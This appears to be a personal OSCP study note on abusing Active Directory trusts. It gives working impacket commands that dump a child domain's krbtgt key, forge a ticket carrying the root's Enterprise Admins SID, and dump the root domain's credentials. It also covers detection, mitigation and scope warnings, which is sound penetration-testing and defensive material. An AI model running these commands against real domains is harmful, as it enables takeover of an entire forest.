---
lang: en
title: "Active Directory trusts: from one domain to the next"
date: 2026-12-27 14:10:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, trusts, kerberos]
description: "Read the direction of a trust the right way round, know why a child domain is worth the whole forest, and what remains between forests."
---

## When to use this

When a domain has a neighbor: a parent, a child, a partner, or a company bought last year.

## Quick commands

```bash
bloodyAD -d dev.corp.local --host dc02.dev.corp.local -u user -p 'password' get trusts
nxc ldap 10.10.20.10 -u user -p 'password' -M enum_trusts
```

## How it works

### The direction

"A trusts B" means that the users **of B** can access the resources **of A**. Access goes the opposite way to trust. Remember it with a house: if I trust you, you are the one who enters my home.

A trust gives a possibility of authentication, not rights. A user from the other side has what *Authenticated Users* has, plus what someone gave them.

| Trust | Where | Extra SIDs |
|---|---|---|
| parent and child, tree root | same forest | accepted |
| external | between two domains | filtered |
| forest | between two forests | filtered |

This last column decides everything.

### Inside a forest: child to root

A ticket contains the list of the user's groups, in the form of SIDs. Inside a forest, a domain accepts SIDs from another one. Whoever controls the child domain can therefore write *Enterprise Admins* of the root domain (number 519) in a ticket.

Collect the child's key, then the SID of both domains:

```bash
impacket-secretsdump -just-dc-user krbtgt dev.corp.local/admin:'password'@dc02.dev.corp.local
impacket-lookupsid dev.corp.local/admin:'password'@dc02.dev.corp.local 0
impacket-lookupsid dev.corp.local/admin:'password'@dc01.corp.local 0
```

Forge the ticket, then use it on the root:

```bash
impacket-ticketer -aesKey <CHILD_KRBTGT_AES256> -domain dev.corp.local -domain-sid <CHILD_SID> \
  -extra-sid <ROOT_SID>-519 -user-id 500 -duration 10 administrator
export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass -just-dc-user 'CORP/krbtgt' \
  dev.corp.local/administrator@dc01.corp.local
```

Impacket offers `raiseChild.py`, which chains these steps. Do them by hand first: you will know which one failed.

The conclusion is worth writing in full in a report: **the security boundary is the forest, not the domain**. Isolating a subsidiary in a child domain does not protect the others.

### Between two forests

SIDs are filtered, so the previous method does not work. What remains is what administrators have configured:

- members from outside in local groups;
- rights given on objects, visible with BloodHound if both domains are collected;
- the same password on both sides.

```bash
ldapsearch -x -LLL -H ldap://dc01.corp.local -D 'user@corp.local' -W \
  -b "CN=ForeignSecurityPrincipals,DC=corp,DC=local" "(memberOf=*)" cn memberOf
```

## Common mistakes

- **Reading the direction backwards.** The first cause of wasted time.
- **Using 512 instead of 519.** *Domain Admins* covers one domain. Also, *Enterprise Admins* exists only in the **root** domain.
- **DNS.** Each domain has its own controllers. Add all the names, and check that both can be resolved.
- **An invented user in the ticket.** Controllers check since 2022, see [forged tickets](/posts/golden-and-silver-tickets/).
- **Leaving the scope.** The neighboring domain may belong to another company. Ask before crossing.

## Detection and mitigation

- Treat each domain of a forest at the same level as the root. For real isolation, separate the forests.
- Keep SID filtering between forests, and enable selective authentication for partners.
- Remove trusts that are no longer used, and review outside members once a year.
- Alert on a ticket or logon whose SID list contains *Enterprise Admins* for an account of a child domain (events 4627 and 4769).

## References

- [How trusts work (Microsoft)](https://learn.microsoft.com/entra/identity/domain-services/concepts-forest-trust)
- [MITRE ATT&CK T1482: Domain Trust Discovery](https://attack.mitre.org/techniques/T1482/)
- [MITRE ATT&CK T1134.005: SID-History Injection](https://attack.mitre.org/techniques/T1134/005/)
